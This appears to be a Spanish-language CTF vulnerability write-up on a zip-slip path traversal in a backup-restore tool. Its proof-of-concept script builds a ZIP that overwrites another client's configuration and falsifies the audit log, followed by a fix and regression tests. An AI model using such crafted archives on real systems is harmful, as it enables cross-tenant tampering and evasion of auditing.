# Custodia de respaldos: Arrayán Archivos

**Resumen**

`custodia/restauracion.py`, `_escribir_entrada()` (líneas 40-58), decide dónde escribe cada archivo usando `info.filename` —el nombre del miembro dentro del ZIP— y no la `Entrada.nombre_logico` que el manifiesto declara y que `manifiesto.normalizar_nombre()` (manifiesto.py, líneas 61-93) valida como ruta segura. `validador.validar()` (validador.py, líneas 36-64) sí normaliza y valida el `nombre_logico` del manifiesto, el cliente, el número/orden de miembros, el tamaño y el SHA-256, pero nunca compara `info.filename` con `entrada.nombre_logico` ni rechaza rutas con `..` en el nombre del miembro del ZIP. La línea 43 hace `os.path.join(espacio, info.filename.lstrip("/"))`, así que un miembro llamado `../cliente-b/config.json` en un respaldo válido de `cliente-a` se escribe en el espacio de `cliente-b`. Lo que un cliente manda no se queda en su espacio.

**Pasos para reproducir**

Todo se ejecutó en un directorio temporal creado con `mktemp -d` (nunca en la carpeta personal, el sistema ni otras rutas), desde `s07-arrayan-archivos/custodia-respaldos/`:

1. Comprobar la línea base del repositorio:

   ```
   python3 -m unittest
   ```

   Salida: `Ran 31 tests in 0.782s` · `OK`.

2. Crear la bóveda temporal y ver el estado inicial de `cliente-b`:

   ```
   TMP=$(mktemp -d)
   python3 -m custodia iniciar --boveda "$TMP/boveda"
   python3 -m custodia estado --boveda "$TMP/boveda" --cliente cliente-b
   sha256sum "$TMP/boveda/clientes/cliente-b/config.json"
   ```

   Salida relevante:

   ```
   Bóveda creada en /tmp/tmp.qubMlylGNz/boveda con los espacios: cliente-a, cliente-b
   Cliente:            cliente-b
   Razón social:       Fundación Musgoalto
   Ciudad:             Sogamoso
   Plan:               custodia-reservada
   Retención (años):   20
   Consulta externa:   no
   Avisos a:           secretaria@musgoalto.example
   Aprobadores:        direccion@musgoalto.example, revisoria@musgoalto.example
   Versión de config.: 7
   a828c072046e3c89b801b81f3311197c12af9e7986580311fe64db303d5fade4  .../clientes/cliente-b/config.json
   ```

3. Armar el respaldo malicioso de `cliente-a` con `zipfile`: el manifiesto describe una entrada válida `config.json` (nombre lógico permitido, SHA-256 y tamaño de su contenido), pero el único miembro del ZIP se llama `../cliente-b/config.json`:

   ```python
   import hashlib, json, zipfile
   from pathlib import Path
   tmp = Path(TMP)
   payload = (json.dumps({
       "cliente": "cliente-b",
       "razon_social": "Fundación Musgoalto",
       "ciudad": "Sogamoso",
       "plan": "custodia-reservada",
       "retencion_anios": 1,
       "consulta_externa": True,
       "aviso_a": "atacante@example.test",
       "aprobadores": [],
       "version_config": 99,
   }, ensure_ascii=False, indent=2) + "\n").encode("utf-8")
   manifiesto = {
       "formato": 2,
       "cliente": "cliente-a",
       "creado": "2026-12-20T12:00:00-05:00",
       "herramienta": "custodia 1.4.2",
       "entradas": [{
           "nombre_logico": "config.json",
           "sha256": hashlib.sha256(payload).hexdigest(),
           "tamano": len(payload),
       }],
   }
   with zipfile.ZipFile(tmp / "respaldo-a-malicioso.zip", "w", compression=zipfile.ZIP_DEFLATED) as z:
       z.writestr("manifiesto.json", json.dumps(manifiesto, ensure_ascii=False, indent=2).encode("utf-8"))
       z.writestr("../cliente-b/config.json", payload)
   ```

   `unzip -l "$TMP/respaldo-a-malicioso.zip"` muestra:

   ```
   295  ...  manifiesto.json
   262  ...  ../cliente-b/config.json
   ```

4. Validar, cargar en la bandeja de `cliente-a` y restaurar con la línea de órdenes:

   ```
   python3 -m custodia verificar --cliente cliente-a "$TMP/respaldo-a-malicioso.zip"
   OUT=$(python3 -m custodia cargar --boveda "$TMP/boveda" --cliente cliente-a "$TMP/respaldo-a-malicioso.zip")
   echo "$OUT"
   python3 -m custodia restaurar --boveda "$TMP/boveda" --cliente cliente-a 4622bcf50a6e70ba
   ```

   Salida:

   ```
   Respaldo válido de cliente-a (creado 2026-12-20T12:00:00-05:00), 1 archivo:
     config.json  (262 B, sha256 84d0d2b81de3…)
   Respaldo aceptado en la bandeja de cliente-a con id 4622bcf50a6e70ba
   Restaurado en el espacio de cliente-a: 1 archivo
     config.json
   ```

   La validación pasa: `validador.validar()` (líneas 55-63) solo comprueba cifrado, tamaño y SHA-256 del miembro contra la entrada, y `nunca mira info.filename`; `carga.recibir()` (carga.py, líneas 30-63) usa `verificar_archivo()` y guarda el ZIP; `carga.restaurar_cargado()` (líneas 76-78) llama a `restaurar_respaldo()`.

5. Ver el estado de `cliente-b` después de restaurar:

   ```
   python3 -m custodia estado --boveda "$TMP/boveda" --cliente cliente-b
   sha256sum "$TMP/boveda/clientes/cliente-b/config.json"
   ```

   Salida:

   ```
   Cliente:            cliente-b
   Razón social:       Fundación Musgoalto
   Ciudad:             Sogamoso
   Plan:               custodia-reservada
   Retención (años):   1
   Consulta externa:   sí
   Avisos a:           atacante@example.test
   Aprobadores:        —
   Versión de config.: 99
   ...
   84d0d2b81de335cc86de4f50308941959bd89e07ae09e9a822b8a932c10a66eb  .../clientes/cliente-b/config.json
   ```

   `retention_anios` pasó de 20 a 1, `consulta_externa` de `false` a `true`, `aprobadores` de dos cuentas a ninguna, `aviso_a` cambió y `version_config` de 7 a 99. El `config.json` de `cliente-a` quedó intacto (su SHA-256 no cambió): el archivo se escribió en otro espacio.

6. La bitácora registra una restauración de `cliente-a` con `archivos: ["config.json"]` y no menciona el destino real `../cliente-b/config.json`:

   ```json
   {"evento": "restauracion", "fecha": "...", "cliente": "cliente-a", "respaldo_sha256": "4622bcf50a6e70ba6f74dea02df35abfb0984b814d4521140e142e7d29e699c1", "archivos": ["config.json"]}
   ```

   Esto ocurre porque `_anotar()` (restauracion.py, líneas 61-75) anota `cliente` (el solicitado) y los `entrada.nombre_logico` devueltos por `_escribir_entrada()`, que no es la ruta usada para escribir.

7. Control negativo: un manifiesto que declara `nombre_logico` con `..` sí se rechaza:

   ```
   python3 -m custodia verificar --cliente cliente-a "$TMP/control.zip"
   ```

   Salida (código 2): `custodia: manifiesto: '../cliente-b/config.json': sube de carpeta`. Es decir, la validación de `nombre_logico` funciona; lo que falta es validar el nombre del miembro del ZIP y usar el nombre lógico para escribir. Con `..` repetidos y un miembro como `../../destino`, la escritura también puede salir de la bóveda (siempre dentro del alcance de permisos del proceso); no hace falta ir más allá de `cliente-b` para demostrar la fuga.

**Impacto**

Un cliente que envía un respaldo (la carga de respaldos a clientes se abre en enero: cada cliente envía su ZIP, Custodia lo valida y lo restaura por su id) puede leer o modificar archivos de otro cliente del mismo Arrayán, rompiendo la regla «lo que un cliente nos mande se queda en su espacio». En la prueba, un ZIP válido de `cliente-a` cambió `config.json` de `cliente-b`: activó la consulta externa, eliminó sus dos aprobadores, cambió la dirección de avisos, redujo la retención de 20 a 1 año y subió la versión de configuración. Con el mismo truco puede sobrescribir documentos, índices o la configuración de cualquier espacio (`../cliente-b/documentos/...`, `../cliente-b/indices/...`), la bitácora o la bandeja, dejando una falsa anotación de restauración en el nombre de `cliente-a`. El impacto es de integridad y de control de acceso/auditoría entre clientes; no hay servidor ni acceso remoto en esta copia, el vector es el respaldo que se sube y restaura.

**Remediación sugerida**

1. En `custodia/validador.py`, `validar()`, dentro del bucle de pares (líneas 55-63), exigir que el nombre del miembro coincida con el `nombre_logico` normalizado de su entrada (admitiendo una barra inicial si se quiere conservar la tolerancia comentada):

   ```python
   if info.filename.lstrip("/") != entrada.nombre_logico:
       raise RespaldoInvalido(
           f"{entrada.nombre_logico}: el nombre del miembro ({info.filename!r}) no coincide con el manifiesto"
       )
   ```

   El formato 2 ya exige que el miembro se comprima con el nombre lógico como nombre dentro del ZIP (`docs/formato-respaldo.md`); `respaldo.crear_respaldo()` lo cumple.

2. En `custodia/restauracion.py`, `_escribir_entrada()` (líneas 40-58), escribir con la ruta lógica ya validada en vez del nombre del miembro y comprobar que el destino resuelto permanece dentro del espacio:

   ```python
   destino = (espacio / entrada.nombre_logico).resolve()
   if espacio.resolve() not in destino.parents:
       raise RestauracionFallida(f"{entrada.nombre_logico}: la ruta sale del espacio del cliente")
   os.makedirs(os.path.dirname(destino), exist_ok=True)
   ```

   `entrada.nombre_logico` ya pasó por `manifiesto.normalizar_nombre()` (sin `..`, sin rutas absolutas, solo `config.json`, `documentos/` e `indices/`); la comprobación de contención es defensa en profundidad aunque la ruta venga validada. En `_anotar()` (líneas 61-75) seguir citando el nombre lógico está bien una vez que sea también la ruta real de escritura.

3. Añadir pruebas de regresión en `tests/test_validador.py` y `tests/test_restauracion.py`: (a) `verificar_archivo()` y `cargar.recibir()` rechazan un ZIP cuyo miembro se llama `../cliente-b/config.json` aunque el manifiesto diga `config.json` con SHA y tamaño correctos; (b) `restaurar_respaldo()` de ese ZIP no cambia la instantánea de `cliente-b`; (c) un respaldo legítimo sigue restaurando `config.json` y `documentos/...` en su propio espacio; (d) un miembro con `../../fuera` también se rechaza. Idealmente comprobar en el validador que `info.filename` contiene solo nombres permitidos y que no hay miembros de más.

Verificación del arreglo (aplicado en una copia del repositorio): las 31 pruebas originales más la prueba nueva pasan (`Ran 32 tests in 0.792s · OK`); el mismo ZIP malicioso falla en `verificar` y `cargar` con `custodia: config.json: el nombre del miembro ('../cliente-b/config.json') no coincide con el manifiesto` (código 2), y el `config.json` de `cliente-b` conserva su SHA-256 inicial.

**Referencias**

- VDP.DO, CTF Noche Bug-ena, reto 26, «Custodia de respaldos: Arrayán Archivos»; `s07-arrayan-archivos/LEEME.md`; `custodia-respaldos/docs/formato-respaldo.md` (formato 2: el miembro en el ZIP lleva el nombre lógico); `custodia-respaldos/CHANGELOG.md` (1.3.0, formato 2, y 1.4.0, restauración).
- Evidencia: `custodia/manifiesto.py` `normalizar_nombre()` líneas 61-93 y `leer()` líneas 108-149; `custodia/validador.py` `validar()` líneas 36-64; `custodia/restauracion.py` `restaurar_respaldo()` líneas 27-37, `_escribir_entrada()` líneas 40-58 y `_anotar()` líneas 61-75; `custodia/carga.py` `recibir()` líneas 30-63 y `restaurar_cargado()` líneas 76-78; `custodia/boveda.py` `ruta_espacio()` líneas 45-50.
- CWE-22: Improper Limitation of a Pathname to a Restricted Directory ("Path Traversal"): https://cwe.mitre.org/data/definitions/22.html
